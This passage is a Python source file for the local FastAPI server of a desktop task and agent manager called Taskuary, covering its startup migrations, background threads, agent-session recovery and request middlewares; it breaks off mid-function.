"""The local HTTP API + built-in minimal web UI. Localhost-only by default; set
[server].token in config to require an X-Taskuary-Token header (for LAN/self-hosting).
"""
import asyncio, collections, contextlib, contextvars, copy, functools, json, re, secrets, sys, threading, time, weakref
from concurrent.futures import ThreadPoolExecutor, TimeoutError as FutureTimeout
from .card import waiting_row
import requests
from starlette.concurrency import run_in_threadpool
from contextlib import asynccontextmanager
from datetime import datetime
from pathlib import Path
from fastapi import BackgroundTasks, FastAPI, HTTPException, Query, Request, WebSocket, WebSocketDisconnect
from fastapi.datastructures import DefaultPlaceholder
from fastapi.routing import APIRoute
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse, Response, StreamingResponse
from pydantic import BaseModel, Field

from . import kinds as task_kinds, slowwhere, turnend
from . import buttons, config, failures, keptlists, spawn, words
from . import mailfiles
from .mailfiles import att_row as _att_row, att_type as _att_type, attachment_path as _attachment_path, served_type
from . import store as store_mod
from .store import SQLiteStore, by_sentence, is_goal, request_reads, task_ref
from .ingest import ingest_message, kept_closed, split_message, task_from_message
from .reports import (PLANNED, REGISTRY, note_app_up, pair, ran as system_ran, render_report, resolve_cfg, run_due_reports, run_one)
from . import agents as hub_agents
from . import workstreams as hub_ws
from . import cli_connections, pathcache
from . import blackboard
from .outputs import page_row as _artifact_row       # a task's artifact as the page draws it (outputs.page_row)
from . import taskstate, stages
from . import search
from . import guard
from . import policy as policy_engine
from . import reshape
from . import terminal as hub_term
from .wrapup import PAUSE_MARKER, REPORTS, pause_note, reply_target, wrap as end_task
from . import aisetup, assistant, demo, deps, learning, memory, operations, outbound, skills, rank, signatures, waitroom
from . import live as live_bus
from . import processing_all
from . import shipped
from . import capture, frozen
if frozen.enabled(): frozen.seal()          # a frozen copy reaches nothing from its first import on (frozen.py)

# whatever the owner's Install button added lives beside their data, not in the build - and it has
# to be importable BEFORE any card reaches for it (deps.py)
deps.use_packages()
cfg = config.load()
from . import backups, __version__
if not demo.enabled() and not frozen.enabled(): backups.before_open(config.db_path(), __version__)       # the schema changes on an upgrade: a copy to go back to first
store = SQLiteStore(config.db_path())
# ...and the app's own start - never any other process that opens the file (a `taskuary` command an agent runs): a thread of an older app waits nowhere
from . import cardrow; cardrow.boot(store)
from . import events as _events; _events.updated(store)
if capture.enabled(): capture.install(store)      # ...and a captured run sends no write from its first import on (capture.py)
# the coding agent's row, in the CONFIG before the loop below copies it into the database
try:
    from loguru import logger as _log                    # loguru is not bound at module scope yet here
    _added = hub_agents.ensure_coding(cfg)
    _split_cli = cli_connections.migrate(cfg)
    if _split_cli: config.backup('config.before-cli-connections.toml')
    # a profile is instructions on any brain: its own CLI leaves it, and the shipped coding profile takes the name `coding` (2026-10-15)
    _config_file = config.home() / 'config.toml'
    if _config_file.exists() and 'provider' in _config_file.read_text(encoding='utf-8'): config.backup('config.before-profiles-on-brains.toml')
    _layered = hub_agents.layer_profiles(cfg, store)
    if _added or _split_cli or _layered:
        config.save(cfg)
    if _layered: _log.info('agents run on the brain their work uses: their own CLI is gone, and the coding agent is `coding`')
except Exception as _e:
    from loguru import logger as _log
    _log.warning(f'could not set up the agent rows: {_e}')
cli_connections.sync(cfg, store)
# DEVELOPER MODE, decided once for a home from before the switch: one that already codes keeps its coding agents (devmode.py)
try:
    from . import devmode
    devmode.migrate(store, cfg)
except Exception as _e:
    from loguru import logger as _log
    _log.warning(f'could not decide developer mode: {_e}')
try:
    # tasks routed to a CLI back when naming a worker named a brain (the 2026-09-16 spec)
    # name the brain this install is already running, once - the line that moves it onto the
    # brain layer, and onto exactly what it ran yesterday
    # first: a brain an older start saved FOR the person that does not run here goes, so the adoption below picks a ready one
    hub_agents.heal_brains(store)
    if hub_agents.adopt_brain_setting(store):
        from loguru import logger as _log
        _log.info(f"the brain layer is on: default_brain = {store.get_setting('default_brain')}")
    _repaired = hub_agents.repair_role_assignees(store)
    if _repaired:
        from loguru import logger as _log
        _log.info(f'corrected {_repaired} task(s) routed to a CLI rather than to a role')
except Exception as _e:
    from loguru import logger as _log
    _log.warning(f'could not correct routed roles: {_e}')
# AN INSTALLED CLI IS NOT A CONNECTED ONE: startup used to connect every known CLI it found on the machine (adopt_installed),
# so a CLI the owner never chose showed up connected and in the pickers (the owner, 2026-10-06: "don't assume if cli
# installed to be used.. don't automatically connect them"). Set it up on its card connects it.
try:
    # one coding agent: the per-CLI coding clones an older setup minted go
    _dropped = hub_agents.drop_cli_clones(cfg, store)
    if _dropped:
        config.save(cfg)
        from loguru import logger as _log
        _log.info(f"one coding agent for every CLI: dropped the coding clones {', '.join(_dropped)}")
except Exception as _e:
    from loguru import logger as _log
    _log.warning(f'could not drop the per-CLI coding clones: {_e}')
# A relaunch opens a NEW chat (retire_dock + funnel.reset_walk) - but not in front of the window. It ran inside the lifespan,
# which uvicorn will not accept a connection until it yields: 629 ms the first call, up to 1,061 ms on the owner's machine
# (2.5-3.5 s on a copy of that store, cold), every launch, with the window saying "can't connect". So it runs on a thread,
# and everything that would see the OLD walk waits for it: every /api request (walk_gate), the four clocks and the catch-up.
_WALK_READY = threading.Event(); _WALK_READY.set()      # set = no reset pending: a test app without a lifespan never waits
_WALK_THREAD = [None]
WALK_WAIT = 15                   # a reset that hangs (a locked store) must not hold the app shut for ever; it logs and lets go


def slim_records():
    "The agents' records kept before slim(), written again in its form, once (codingchat.slim_kept) - a lifespan thread the tests stop."
    from . import codingchat
    codingchat.slim_kept()


def prime_adapters():
    "The agents' ACP adapters, started once and let go a while after launch (agents.prime_adapters) - a lifespan job of its own name."
    hub_agents.prime_adapters()


def _harness_ready(name: str):
    "A CLI installed or updated (cliinstall.ON_DONE): the starts queued on it are due now (harness.ready_again)."
    from . import harness
    harness.ready_again(store, name)
from . import cliinstall as _cliinstall
_cliinstall.ON_DONE.append(_harness_ready)


WARM_OPENS = 8           # the tasks at the top of the walk's line read ahead as the app starts (_warm_reads)
def _warm_reads():
    """THE PAGE'S FIRST READS, MADE BEFORE IT ASKS (the owner's restart, 2026-11-16: the setup, first-run and agents reads each looked for
    every AI CLI on every PATH folder, and the rail was built from nothing, all inside the page's first requests - 2-6 s each, on top of the
    start's own work). The same reads the page makes, on this thread while the window opens: each keeps what it found (pathcache, the rail,
    the cards), and a read the page makes after a write still sees the write.
    The rail last - built from nothing it is the long one - and once the launch's new chat is in place (_new_walk): built before it, the new
    dock task moved the rail under it and the page's first read built it all again."""
    # ...the rail on a thread of its own, from the start: behind the three reads before it, the page asked for it first and waited out
    # the agents read too (the owner's restart, 2026-12-08: "agents" 3.4 s, then the rail - its first read took 7 s)
    from . import firstrun, setup as setup_mod
    def read(name, f):
        try: f()
        except Exception as e: logger.debug(f'warm reads: {name} not made ahead - {e}')
    # ...and the task Next will bring, which the page reads ahead as it draws the rail (taskDetail.prefetchTask): its first open built the
    # process's own reads - the code it loads, the names every sender goes by, the banner count - inside his request (a replay of real
    # tasks, 2026-12-09: 2.6-4.9 s on the start's first open, 0.2-0.4 s on the same read after)
    # ...AND THE TASKS UNDER IT, each read into its read model (_open_kept) before the page reads them ahead and he presses onto them (the
    # owner, 2026-12-14: "Instant is the goal for every freaking button"): one task was read, the others built inside the page's first reads
    # and his first presses - 0.7 s the second Next after a start. A first read lets the log catch up with what was left at rest
    # (chatlog.catch_up), which moves its name: that one is read once more behind the pass, and kept
    def rail_then_next():
        from . import chatlog
        _walk_settled(); p = _pile_payload(force=True) or {}
        b = str((p.get('walk') or {}).get('below') or '')
        b = b[5:].split(',')[0] if b.startswith('fyis:') else b          # ...a batch of FYIs by its first row, as the page marks it (nextMarkerKey)
        rows = p.get('items') or []
        at = next((n for n, i in enumerate(rows) if b and i.get('key') == b), None)
        tids = list(dict.fromkeys(i['tid'] for i in (rows[at:] if at is not None else []) if i.get('tid')))[:WARM_OPENS]
        again = [t for t in tids if _open_kept(t)[1] is None and _open_name(t)]
        if again: chatlog.settled(30)
        for t in again: _open_kept(t)
    rail = threading.Thread(target=read, args=('rail', rail_then_next), daemon=True, name='warm-rail')
    rail.start()
    # ...and npm's global list, the CLI cards' connector line (the real-data walk, 2026-12-08: Connections' AI CLIs came 19 s after the page,
    # behind a first `npm ls -g` in its request)
    # ...and what a task's open reads of the whole mailbox, kept from then on and grown by each arrival: who is who by name, and the openings
    # a stamped lead is counted in (the frozen copy, 2026-12-09: the first open after a start built both, 1.6-3.7 s)
    from . import acpadapter, general, ingest
    for name, f in (('setup', lambda: setup_mod.page(store)), ('first run', lambda: firstrun.state(store)), ('agents', agents),
                    ('npm', acpadapter.installed), ('names', lambda: ingest.known_names(store)), ('leads', lambda: general.warm_heads(store))):
        read(name, f)
    rail.join()


def _fresh_walk():
    "The chat put away and the table put down: a relaunch, and his New chat."
    from . import funnel as _f
    from .general import retire_dock
    # ...A RELAUNCH PUTS THE TABLE DOWN: nothing is selected before he starts anything (the owner, 2026-12-05: "nothing should be selected
    # before i start anything and if something is, it should be the first one") - kept up (633ee4cb9), the row he was last on stood
    # ringed on the rail under the day's opener. A card that waits still waits on its task (locked rule 7); Walk starts at the top
    if retire_dock(store, ACTOR) is not None: _f.reset_walk(store)
    # ...and a chat nobody spoke in is kept, its table put down all the same (the frozen-copy start, 2026-12-09: the row last on screen came
    # back up under the opener, and the start's first read of it waited out the whole first rail before Back and Next stood)
    else:
        from . import railwalk
        railwalk.reset(store)


def _new_walk():
    try: _fresh_walk()
    except Exception as e: logger.warning(f'assistant dock retire failed: {e}')
    finally: _WALK_READY.set()


def _start_new_walk():
    _WALK_READY.clear()
    _WALK_THREAD[0] = t = threading.Thread(target=_new_walk, daemon=True, name='taskuary-new-walk')
    t.start()
    return t


def _walk_settled(timeout: float = WALK_WAIT) -> bool:
    """Wait until the launch's new walk is in place - free once it is (one is_set check)."""
    if _WALK_READY.is_set() or _WALK_READY.wait(timeout): return True
    logger.warning(f'the new chat was not ready after {timeout:.0f}s - going on without it'); return False


def quiet_resets(loop) -> None:
    """A BROWSER THAT DROPS ITS CONNECTION IS NO ERROR (the owner's live log, 2026-12-01): Python 3.10's Windows proactor loop logs a traceback,
    "Exception in callback _ProactorBasePipeTransport._call_connection_lost ... ConnectionResetError: [WinError 10054]", each time a page
    closes a socket under it. Exactly that one is let go; everything else goes to the handler the loop had."""
    was = loop.get_exception_handler()
    def handler(lp, ctx):
        if isinstance(ctx.get('exception'), ConnectionResetError) and '_call_connection_lost' in str(ctx.get('handle') or ctx.get('message') or ''): return
        was(lp, ctx) if was else lp.default_exception_handler(ctx)
    loop.set_exception_handler(handler)


@asynccontextmanager
async def _lifespan(_app):
    live_bus.bind(asyncio.get_running_loop())
    quiet_resets(asyncio.get_running_loop())
    try:                                              # Taskuary's own browser, where a CLI agent's shell finds it by name
        from . import browserruntime; browserruntime.on_path()
    except Exception as e: logger.warning(f'browser folder not put on PATH: {e}')
    # ONE LIVE TASKUARY PER DATA FOLDER (instance.py): every way in - the CLI, the desktop, --server-only - comes through here
    from . import instance, hooks as _hooks, spawn
    if not instance.claim(_hooks.base_url()):
        at = instance.holder().get('url')
        raise RuntimeError(f"another Taskuary is already running on {config.home()}{f' at {at}' if at else ''} - open that one, or quit it first")
    # A FROZEN COPY IS ONLY LOOKED AT (frozen.py): the store made readable and its rail built, and not one step more - no agent ended or
    # resumed, no CLI looked at, no poller, clock, bridge or catch-up
    if frozen.enabled():
        frozen.seal()
        from .processing_startup import initialize
        initialize(store, live_state=[])
        logger.info('frozen: started with nothing polling, running or reaching out')
        try:
            async with processing_all.membership_lifecycle(store):
                yield
        finally: instance.release()
        return
    # A CAPTURED RUN (capture.py) works, and reaches his accounts only to read: no poller, bridge or clock of his, nothing of his live app's touched
    cap = capture.enabled()
    # ...and the agents a run of this folder that died left running are ended before any new one starts (spawn.close_left)
    try:
        if not cap and (n := spawn.close_left()): logger.info(f'ended {n} agent process(es) the last run left running')
    except Exception as e: logger.warning(f'agent processes the last run left were not ended: {e}')
    is_demo = demo.enabled()
    if not is_demo:
        # Capture historical read results before startup catch-up, worker repair,
        # or New chat can change the inputs. Schema construction alone never cuts over.
        from .processing_startup import initialize
        initialize(store, live_state=[])
        # Preserve the owner's existing opt-out before bridges, catch-up, or drain
        # admission can ingest anything. Failure must not enable unattended work.
        store.upgrade_auto_start()
        # ...and what a click reads that only a process or the network can tell - each AI card's harness and model list, a CLI's catalogue, the
        # calendar - kept behind the start and on its own clock (keptlists): a task open or the rail reads what is kept, never asks
        try: keptlists.start(store)
        except Exception as e: logger.warning(f'the kept lists were not started: {e}')
        from . import firstrun as _firstrun
        try: _firstrun.settle_existing(store)         # a working install is not sent back into setup by the new Finish button
        except Exception as e: logger.warning(f'first-run finish flag not settled: {e}')
        try: _firstrun.offer_about(store)             # ...but one that never answered About your work opens on it, once
        except Exception as e: logger.warning(f'About your work not offered: {e}')
        try: from . import proposals as _p; skills.folder(); _p.retire_skill_cards(store)   # the pages kept as playbooks are skills now; a skill card still waiting is greyed
        except Exception as e: logger.warning(f'the old playbooks were not moved: {e}')
        try: skills.purge()                        # Recently deleted keeps a skill KEEP_DAYS, then it goes for good
        except Exception as e: logger.warning(f'deleted skills not purged: {e}')
        try: skills.seed()                         # ...and the few a home starts with, each offered once (skills.seed)
        except Exception as e: logger.warning(f'starter skills not filed: {e}')
        try:                                          # Recently deleted keeps a report or a rule KEEP_DAYS, then it goes for good
            from . import recentlydeleted; recentlydeleted.purge(store)
        except Exception as e: logger.warning(f'Recently deleted not purged: {e}')
        backups.start(config.db_path())               # a copy of the database and its files once a day, the newest three kept
        # ...and the agents' records kept before slim(), written again in its form, once
        threading.Thread(target=slim_records, daemon=True, name='taskuary-slim-records').start()
    else:
        # THE DEMO WORLD IS A FINISHED INSTALL: the settle above never runs for it, so its flag stayed unset and read as "not finished" -
        # every demo, and every browser test in CI, opened on setup instead of the day (2026-10-15)
        from . import firstrun as _firstrun
        store.set_setting(_firstrun.DISMISSED, '1', 'demo')
    if not _open_drain_workers(store):
        raise RuntimeError('previous triage drain still owns this store')
    # the demo builds its world and puts agents on the board BEFORE anything else runs - and
    # never polls, never bridges, never catches up on a mailbox that does not exist
    if is_demo:
        demo.seal()
        try:
            demo.seed(store)
            demo.start_sessions(store)
            # ...and the demo's rail is built the way a real install's is (processing_unread), not the legacy funnel:
            # a goal is one row only there (spec 2026-10-12), and the demo is where the owner looks at the product
            from .processing_startup import initialize
            initialize(store, live_state=[])
        except Exception as e: logger.warning(f'demo seed failed: {e}')
        try:
            async with processing_all.membership_lifecycle(store):
                yield
        finally: instance.release()
        return
    # No interactive or headless worker survives into this process. Repair any persisted
    # in-progress/running flags before the Board and funnel get their first read.
    hub_term.recover_after_restart(store)
    try: from . import verdicts as _verdicts; _verdicts.resume_queued(store)      # ...and a press queued behind a turn the restart ended runs now (locked rule 7)
    except Exception as e: logger.warning(f'queued presses not resumed: {e}')
    try: from . import workflows as _workflows; _workflows.resume_owed(store)      # ...and a routine's run that waited for one
    except Exception as e: logger.warning(f'a routine run that waited for a turn was not started - {e}')
    # ...and a command his press started that ran on through the restart is followed again to its end - or settled, ended meanwhile (serve.resume)
    from . import serve as _serve
    try: _serve.resume(store)
    except Exception as e: logger.warning(f'commands his press started were not followed again: {e}')
    # ...and a stop a close owed when the app went down - quit between Done and the stop behind it - is finished (concierge.stops_owed)
    try: from . import concierge as _concierge; _concierge.stops_owed(store)
    except Exception as e: logger.warning(f'stops owed at the quit were not finished: {e}')
    # ...and a chat turn the restart cut keeps what it said, with a line that it was cut (general.keep_cut_turns)
    from . import general as _general
    try: _general.keep_cut_turns(store)
    except Exception as e: logger.warning(f'turns cut by the restart not kept: {e}')
    # ...and a start the restart cut before its turn began reads over on its row (turnend.unowned): nothing is started because of it
    try: turnend.unowned(store)
    except Exception as e: logger.warning(f'starts cut by the restart not ended: {e}')
    # ...and a task he had closed, open only for a check the restart cut, is closed again with its check due again (checkback.recover)
    try: from . import checkback as _checkback; _checkback.recover(store)
    except Exception as e: logger.warning(f'checks cut by the restart not put back: {e}')
    # ...and a routine's run of steps it cut says so on its task (flow.keep_cut_runs) - never walked again by itself
    from . import flow as _flow
    try: _flow.keep_cut_runs(store)
    except Exception as e: logger.warning(f'routine runs cut by the restart not said: {e}')
    # ...and a post the restart cut while Taskuary put it up on its card moves on to its agent (sitepost.sweep) - never "posting" for good
    try: from . import sitepost as _sitepost; _sitepost.sweep(store)
    except Exception as e: logger.warning(f'posts cut by the restart not handed on: {e}')
    # ...and which coding tasks run on an AI card is known again before anything reads a task (general.recall_cards)
    try: _general.recall_cards(store)
    except Exception as e: logger.warning(f'coding tasks on an AI card not recalled: {e}')
    # ...and an agent the restart cut off while it asked the owner is back at its question (resume_asking) - off the window's path
    if not cap: threading.Thread(target=resume_asking, daemon=True, name='resume-asking').start()
    # ...and the browsers this folder's last run left open are its own to close (instance.claim made it the one live run) - off the
    # window's path, each close can take seconds
    if not cap: threading.Thread(target=close_orphan_browsers, daemon=True, name='browser-orphans').start()
    # ...and the door what agents send goes out by (outgoing) stands before any of them starts
    from . import outgoing as _outgoing
    if not cap: _outgoing.start(store)
    from . import sandboxsetup
    try: cap or (sandboxsetup.build(store), sandboxsetup.ahead())   # ...the wall's missing ACEs on his folders, and his settings in the agents' home: in the background
    except Exception as e: logger.warning(f'the wall was not checked at launch: {e}')
    # ...and a batch whose close waited on a turn the restart ended (batch.TAG) closes now, its report from the saved transcript
    from . import batch as _batch
    try: _batch.recover_later(store)
    except Exception as e: logger.warning(f'pending batch closes not recovered: {e}')
    # ...and a session's write-up the restart cut short (writeup.py) is finished from the harvest it saved - and its close made
    from . import writeup as _writeup
    try: _writeup.resume(store)
    except Exception as e: logger.warning(f'interrupted write-ups not resumed: {e}')
    from . import wabridge
    try:
        cap or wabridge.start_configured(store)      # the launch grace is spent by the first poll (wabridge.ready), never here
    except Exception as e: logger.warning(f'wa bridge startup failed: {e}')
    try:                                      # Codex's hooks write a spool, not a request (hooks.py): read it
        from . import hooks as _hooks
        _hooks.start_codex_spool()
    except Exception as e: logger.warning(f'codex hook spool not started: {e}')
    try:                           # reminders and due days come due on start, before any mail is read (remind.tick)
        from . import remind
        cap or remind.tick(store)
    except Exception as e: logger.warning(f'reminders on start skipped: {e}')
    _start_new_walk()              # a relaunch opens a NEW chat rather than resuming the last one - off the window's path
    threading.Thread(target=_warm_reads, daemon=True, name='warm-reads').start()     # the page's first reads, made before it asks
    if not demo.enabled():          # ...and the agents' adapters, loaded once in the background so his first ask does not wait on a cold start
        threading.Thread(target=prime_adapters, daemon=True, name='prime-adapters').start()
    cap or catch_up_on_startup()          # defined below; resolved when the app actually starts
    try:                           # archived chats past their keep-days go on the app's own clock (PW-158), never on a history read
        from . import retention
        retention.tick(store)
    except Exception as e: logger.warning(f'chat retention skipped: {e}')
    try:                           # ...and the WhatsApp bridge's own log, which loguru never sees
        from . import wabridge
        wabridge.trim_log(store)
    except Exception as e: logger.warning(f'whatsapp log trim skipped: {e}')
    _heal_owner_docs()
    _refresh_soul_connections()
    memory.migrate(store)          # LEARNED.md read into the three stores, once (r10, 2026-11-23) - before anything else writes the memory
    try:                           # ...and what is owed, read into its ledger once (owed.py, 2026-12-12)
        from . import owed
        if (n := owed.migrate(store)): logger.info(f'owed: {n} open ask(s) and promise(s) read into the ledger')
    except Exception as e: logger.warning(f'owed: the ledger was not read in: {e}')
    try:                           # the app-wide mark-read setting as each card's own choice, once (2026-11-16) - before any poll reads it
        from . import filing
        if (n := filing.migrate(store)): logger.info(f'mark-read choice moved onto {n} card(s)')
    except Exception as e: logger.warning(f'mark-read choice not moved onto the cards: {e}')
    try:                           # ...and a title from before titles were said without a password (walk 19)
        if (n := store.scrub_titles()): logger.info(f'{n} task title(s) no longer carry a password')
    except Exception as e: logger.warning(f'titles not scrubbed: {e}')
    try:                           # ...and one Authority per system: doors set apart before it are brought to the strictest of them (2026-12-19)
        for sys_, to in store.align_system_scopes(): logger.info(f'{sys_}: every way in now at {to} Authority - the strictest its cards had')
    except Exception as e: logger.warning(f'Authority not aligned across a system\'s cards: {e}')
    try:                           # ...and the old four priorities as the new three, once (2026-10-25)
        if (moved := store.migrate_priorities()): logger.info(f'priorities renamed to regular / important / urgent: {moved}')
        from . import dashboards                                   # ...and a saved dashboard's cuts on them
        if (n := dashboards.migrate_priorities(store)): logger.info(f'{n} dashboard(s) now cut on regular / important / urgent')
    except Exception as e: logger.warning(f'priority rename skipped: {e}')
    try:                           # ...and the built-in dashboard as it is drawn now
        from . import dashboards
        # ...every earlier layout of it nobody edited, today's (2026-11-24: what the AI spent; the AI-use tiles of 2026-11-06 and -07 with it)
        if (n := dashboards.migrate_glance(store)): logger.info(f'{n} unedited built-in dashboard(s) now draw what the AI spent')
    except Exception as e: logger.warning(f'AI-use tiles not added: {e}')
    try:                           # ...and a change card waiting from before, drawn as its new words (2026-11-24)
        from . import proposals
        if (n := proposals.cards_waiting(store)): logger.info(f'{n} waiting change card(s) now show their new words')
    except Exception as e: logger.warning(f'waiting change cards drawn as filed: {e}')
    _fold_habits()                 # the habits row of before closed: his own acts confirm a learned line now (learning.close_habits_row)
    try: cap or blackboard.schedule_due(store, startup=True)   # a retry backing off when the app closed is re-armed, not reset (PW-085), and a slot wait runs
    except Exception as e: logger.warning(f'retry scheduling skipped: {e}')
    try:                           # historical triage failures stored as filed become retriable errors, once (PW-040)
        n = store.upgrade_triage_failures()
        if n: logger.info(f'{n} historical triage failure(s) now show as errors with a retry')
    except Exception as e: logger.warning(f'triage-failure upgrade skipped: {e}')
    note_app_up(store, start=True)   # this launch, so a shut-overnight gap is not read as a dead scheduler
    if not cap:                    # ...a captured run's clocks stay still: they read his mail and his phone's chats, and write back what they read
        threading.Thread(target=poll_forever, daemon=True).start()
        threading.Thread(target=reports_forever, daemon=True).start()   # the reports' own clock - never the mail's
        threading.Thread(target=quick_forever, daemon=True).start()   # the chat clock, never behind a slow sync
        threading.Thread(target=doorway_forever, daemon=True).start()  # the assistant chat, answered as fast as it is typed
    waitroom.watch(store)          # notes queued for a working agent land when it stops
    from . import reasonnet
    cap or reasonnet.watch(store)         # Reason Network: held messages and replies, while its card is on (reasonnet.py)
    from . import asks
    asks.watch(store)              # what the owner asked for is said back at its door when it moves (asks.py)
    from . import msauth
    msauth.on_rotate = lambda cid, rt: store.save_connector({'ConnectorId': cid, 'Secret': rt}, 'msauth')   # a rotated Microsoft refresh token outlives a restart
    from . import chatgptauth
    chatgptauth.on_rotate = lambda cid, rt: store.save_connector({'ConnectorId': cid, 'Secret': rt}, 'chatgptauth')   # ...and a ChatGPT one
    chatgptauth.on_mint = keptlists.soon   # ...and a call that renewed it: the plan's model list, which never renews it itself, is read behind it
    from . import sharing   # imported here, before the first request: imported on the start's own thread it raced the first requests (a card's Enable read back Off)
    if not cap: threading.Thread(target=share_start, name='taskuary-share-start', daemon=True).start()   # links on: their own port
    from . import awake
    awake.start(store)             # the computer stays awake while an agent or a workflow runs, and only then (awake.py)
    try:
        async with processing_all.membership_lifecycle(store):
            yield
    finally:
        t = _WALK_THREAD[0]
        if t is not None and t.is_alive(): t.join(WALK_WAIT)   # never close the store under it
        _WALK_READY.set()
        awake.stop()               # ...and sleep is allowed again once nothing here can run
        reasonnet.stop()           # ...and the Reason Network clock ends with the store it reads
        _close_permits()           # a permit holds for days: released, its thread returns and the process can exit
        if not _close_drain_workers(timeout=DRAIN_WAIT, target_store=store):
            logger.warning('triage drain still stopping during shutdown')
        # Both watched PTYs and one-shot CLI brains are children of this process. An orderly
        # Taskuary close owns them: leaving them alive creates invisible Claude/Codex sessions
        # that can keep consuming resources after there is no UI capable of reaching them.
        hub_term.shutdown_sessions()
        hub_agents.shutdown_cli_children()
        # ...and a chat that was promised a follow-up hears what the close did to it, instead of nothing (B3, 2026-10-11)
        from . import remote_assistant
        try: remote_assistant.promises_closing(store)
        except Exception as e: logger.warning(f'closing: the phone promises were not told - {e}')
        try: sharing.stop_listener()   # the share port closes with the app
        except Exception as e: logger.warning(f'closing: the share listener did not stop - {e}')
        instance.release()           # the next start in this process (a test, a restart) takes the folder again

class _EncodedRoute(APIRoute):
    """EVERY ANSWER IS ENCODED ON ITS OWN WORKER THREAD (_encoded): a plain route's dict went back to FastAPI, which ran jsonable_encoder over
    it on the event loop - the Assistant's history, a dashboard's 1.4 MB of rows, the bell - and every other request, a press's included,
    waited behind it (2026-12-03: Next ~2 s, a dashboard ~3 s on "Reading its rows" while the page's polls landed)."""
    def __init__(self, path, endpoint, **kw):
        # ...a route that names its own answer (an HTML page, a status) keeps it as FastAPI makes it
        if not asyncio.iscoroutinefunction(endpoint) and isinstance(kw.get('response_class'), DefaultPlaceholder) and kw.get('status_code') is None:
            f = endpoint
            def answer(*a, **k):
                with request_reads(): out = f(*a, **k)          # ...each fact read once while the answer writes nothing (store._REQ)
                return out if isinstance(out, Response) else _encoded(out)
            endpoint = functools.wraps(f)(answer)
            # ...AND AN AGENT'S OWN CALL NEVER TAKES A THREAD THE PAGE READS BY (the walk of 2026-12-10: reads slow with no cause logged):
            # its write may wait at a card for his press, days (agenttools.in_line, wait_for) - parked where every held call is
            if not {'GET', 'HEAD'} & set(kw.get('methods') or ['GET']):
                @functools.wraps(f)
                async def endpoint(**k):
                    if _SESSION_ASKS.get(): return await _attended(next((x for x in k.values() if isinstance(x, Request)), None), functools.partial(answer, **k))
                    return await run_in_threadpool(answer, **k)
        super().__init__(path, endpoint, **kw)


_SESSION_ASKS = contextvars.ContextVar('taskuary_session_asks', default=False)      # is this request an agent's or a stranger's session's (token_gate)

def _crashed(request, e) -> JSONResponse:
    # WHAT BROKE, IN THE PAGE. The trace goes to taskuary.log as it always has, but the browser
    # got a bare 500 with no body - so the Timeline sat on "Loading timeline" for ever and the
    # assistant said "Request failed with status code 500" and nothing else, on a machine whose
    # owner had no reason to know a log file existed (the owner, 2026-09-22: "it's not showing
    # the error anywhere"). One line of it here, and where the rest of it is.
    logger.opt(exception=e).error(f'{request.method} {request.url.path} crashed')
    from . import logs
    return JSONResponse({'detail': f'{type(e).__name__}: {str(e)[:300] or "no message"}',
                         'where': f'{request.method} {request.url.path}',
                         'log': logs.where(), 'code': 'crashed'}, status_code=500)


app = FastAPI(title='Taskuary', docs_url='/api/docs', lifespan=_lifespan)
app.router.route_class = _EncodedRoute
ACTOR = 'owner'
# Attaching a terminal repaints it: the rendered replay, then the one-column wiggle's full redraw.
# That output is ours, not the agent's, so idle() must not count it (Term.quiet_for).
ATTACH_QUIET = 10


from loguru import logger
import sqlite3, time as _time
QUIET_GETS = {'/api/ingest/status'}     # polled GETs that are not logged when they succeed (request_log)
SLOW_REQUEST = 5.0                      # seconds: a request this slow is logged at INFO with its store.lock wait (request_log)

@app.middleware('http')
async def walk_gate(request: Request, call_next):
    # innermost (registered first): a refused request never waits. /api/health is the desktop's "is it up" pulse
    if not _WALK_READY.is_set() and request.url.path.startswith('/api') and request.url.path != '/api/health':
        await asyncio.to_thread(_walk_settled)    # the first rail, chat or pile read sees the new walk, never yesterday's
    return await call_next(request)

PRESENCE_SKIP = {'/api/concierge/arrive', '/api/health'}     # arrive keeps its own book: its gap is the greeting's (welcome.arrive)

@app.middleware('http')
async def owner_presence(request: Request, call_next):
    # WHAT THE OWNER DID IS WHERE THEY WERE: every press and send is one, so "while you were away" counts from a real silence
    # (welcome.touch) and not from the morning's gap all day. GETs are the page's own polls, an agent's call is not the owner.
    resp = await call_next(request)
    p = request.url.path
    pressed = request.method != 'GET' and p.startswith('/api') and p not in PRESENCE_SKIP and resp.status_code < 400
    if pressed and guard.scope_of(cfg['server'], request.headers) == guard.OWNER:
        from . import welcome
        # never waits: not on the thread pool (to_thread hung under a patched threading.Thread), nor on store.lock - kept in memory,
        # written by the next tick (welcome.pressed)
        try: welcome.pressed(store)
        except Exception as e: logger.debug(f'presence not kept - {e}')
    return resp

# ANY MOVE ENDS A WATCH (watch.py, the owner, 2026-11-01: "un-watch it by opening it and pressing any move"): a press on the task's own
# moves, its draft's or its mail's reply - never a read, a note, a picture for the agent or Watch it itself. Mark done ends it by closing.
# ...and a line he types to its agent ends it on the line's own road (general.take_line), before the turn it waits on
WATCH_ENDS = re.compile(r'^/api/(?:tasks/(?P<tid>\d+)(?:/(?:remind|dispatch|code|continue-work|resume|not-coding|'
                        r'not-a-task|split|merge|handoff|emails|offer|clarify|answer|wrap|repo|agent/stop|pause))?'
                        r'|reviews/(?P<rid>\d+)/(?:decide|closeout/[a-z_]+)|messages/(?P<mid>\d+)/(?:reply|calendar|dispatch))$')

def _end_watch(m) -> None:
    from . import watch
    # ...the task a card or a mail is on, read with it in one statement - its watch is all that is asked of it
    if m['tid']: t = store.get_task(int(m['tid']))
    elif m['rid']: t = store._one('SELECT t.* FROM review r JOIN task t ON t.TaskId=r.TaskId WHERE r.ReviewId=?', (int(m['rid']),))
    else: t = m['mid'] and store._one('SELECT t.* FROM message g JOIN task t ON t.TaskId=g.TaskId WHERE g.MessageId=?', (int(m['mid']),))
    if t: watch.stop(store, int(t['TaskId']), ACTOR, t)

@app.middleware('http')
async def watch_ends(request: Request, call_next):
    resp = await call_next(request)
    # ...once the move has ended: a press answered `working` (decide) ends it as its act ends
    if request.method != 'GET' and resp.status_code < 400 and 'preference-applied' not in resp.headers and (m := WATCH_ENDS.match(request.url.path)) \
            and guard.scope_of(cfg['server'], request.headers) == guard.OWNER:
        # ...on anyio's own workers: asyncio.to_thread makes a threading.Thread, which a test patching it would hold forever
        try: await run_in_threadpool(_end_watch, m)
        except Exception as e: logger.debug(f'watch not ended after {request.url.path} - {e}')
    return resp

MOVES = re.compile(r'/api/(?:walk/|tasks/\d+/open$)')
@app.middleware('http')
async def request_log(request: Request, call_next):
    t0 = _time.time()
    from . import slowwhere
    watch = slowwhere.begin(request.scope)          # ...and where its time went, said on its slow line (slowwhere)
    try:
